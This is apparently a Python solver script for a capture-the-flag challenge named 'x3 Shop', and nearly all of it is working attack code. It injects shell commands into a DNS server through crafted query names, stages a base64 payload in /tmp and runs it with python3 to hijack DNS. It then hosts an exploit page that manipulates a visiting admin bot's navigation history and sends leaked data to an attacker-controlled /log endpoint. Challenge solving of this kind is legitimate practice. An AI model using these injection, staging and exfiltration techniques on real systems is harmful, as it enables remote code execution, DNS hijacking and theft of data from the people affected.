import argparse
import base64
import json
import re
import threading
import urllib.parse
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

from dnslib import DNSRecord

parser = argparse.ArgumentParser(description='x3 Shop solver')
parser.add_argument('--bot', default='http://bot:3000', help='bot base URL')
parser.add_argument('--dns', default='dns:53', help='DNS server host:port')
parser.add_argument('--shop', default='x3.net:443', help='shop endpoint host:port')
parser.add_argument('--cdn', default='cdn.x3.net:80', help='CDN endpoint host:port')
parser.add_argument('--exploit-url', required=True, help='public HTTPS URL that reaches --listen-port')
parser.add_argument('--listen-port', type=int, default=8080)
parser.add_argument('--record', action='append', default=[], help='extra name=ip answer for the hijacked DNS')
args = parser.parse_args()

DNS_HOST, DNS_PORT = args.dns.rsplit(':', 1)
SHOP_ORIGIN = f'https://{args.shop}'.removesuffix(':443')
CDN_ORIGIN = f'http://{args.cdn}'.removesuffix(':80')
CDN_HOST = args.cdn.rsplit(':', 1)[0].lower()
EXPLOIT_URL = args.exploit_url.rstrip('/')
TARGET = f'{CDN_ORIGIN}/view/1'


def rce(command):
    assert ' ' not in command and all(len(label) <= 63 for label in command.split('.')), command
    try:
        DNSRecord.question(command).send(DNS_HOST, int(DNS_PORT), timeout=5)
    except Exception:
        pass


def lookup(name):
    reply = DNSRecord.parse(DNSRecord.question(name).send(DNS_HOST, int(DNS_PORT), timeout=5))
    return [str(rr.rdata) for rr in reply.rr]


def take_over_dns():
    payload = Path(__file__).with_name('takeover.py').read_text()
    for name, value in {
        '__CDN_HOST__': CDN_HOST,
        '__SHOP_ORIGIN__': SHOP_ORIGIN,
        '__EXFIL_URL__': f'{EXPLOIT_URL}/log',
        '__EXTRA_RECORDS__': dict(record.split('=', 1) for record in args.record),
    }.items():
        payload = payload.replace(name, repr(value))
    blob = base64.b64encode(payload.encode()).decode()
    print(f'{CDN_HOST} resolves to {lookup(CDN_HOST)}')
    rce('$(rm${IFS}-f${IFS}/tmp/b)')
    for i in range(0, len(blob), 40):
        rce('$(echo${IFS}%s>>/tmp/b)' % blob[i:i + 40])
    rce('$(base64${IFS}-d${IFS}/tmp/b>/tmp/x.py)')
    rce('$(python3${IFS}/tmp/x.py)')
    print(f'after the takeover {CDN_HOST} resolves to {lookup(CDN_HOST)}')


flag = threading.Event()
state = {'flipped': False, 'flag': None}


class Exploit(BaseHTTPRequestHandler):
    def html(self, body):
        self.send_response(200)
        self.send_header('Content-Type', 'text/html')
        self.send_header('Cache-Control', 'no-store')
        self.end_headers()
        self.wfile.write(body.encode())

    def do_GET(self):
        url = urllib.parse.urlsplit(self.path)
        if url.path == '/':
            state['flipped'] = False
            print('bot opened the exploit page')
            return self.html(
                f"<script>const w=open('/a','w');"
                f"setTimeout(()=>{{w.location={json.dumps(TARGET)}}},1500);"
                f"setTimeout(()=>{{w.location='/c'}},4000)</script>")
        if url.path == '/a':
            if state['flipped']:
                print(f'back/forward to /a, redirecting to {TARGET}')
                self.send_response(302)
                self.send_header('Location', TARGET)
                self.send_header('Cache-Control', 'no-store')
                self.end_headers()
                return
            return self.html('a')
        if url.path == '/c':
            return self.html("<script>fetch('/flip').then(()=>history.go(-2))</script>")
        if url.path == '/flip':
            state['flipped'] = True
            self.send_response(204)
            self.end_headers()
            return
        if url.path == '/log':
            leaked = urllib.parse.unquote(url.query)
            print(f'leaked: {leaked}')
            match = re.search(r'x3c\{[^}]*\}', leaked)
            if match:
                state['flag'] = match.group(0)
                flag.set()
            self.send_response(204)
            self.end_headers()
            return
        self.send_response(404)
        self.end_headers()

    def log_message(self, *args):
        pass


def send_bot():
    data = urllib.parse.urlencode({'url': f'{EXPLOIT_URL}/'}).encode()
    try:
        with urllib.request.urlopen(f'{args.bot.rstrip("/")}/visit', data=data, timeout=60) as response:
            print(f'bot: {response.read().decode()}')
    except Exception as error:
        print(f'bot request failed: {error}')


take_over_dns()
threading.Thread(target=ThreadingHTTPServer(('0.0.0.0', args.listen_port), Exploit).serve_forever, daemon=True).start()
print(f'sending the bot to {EXPLOIT_URL}/')
threading.Thread(target=send_bot, daemon=True).start()
if flag.wait(60):
    print(f'flag: {state["flag"]}')
else:
    print('no flag')
    raise SystemExit(1)
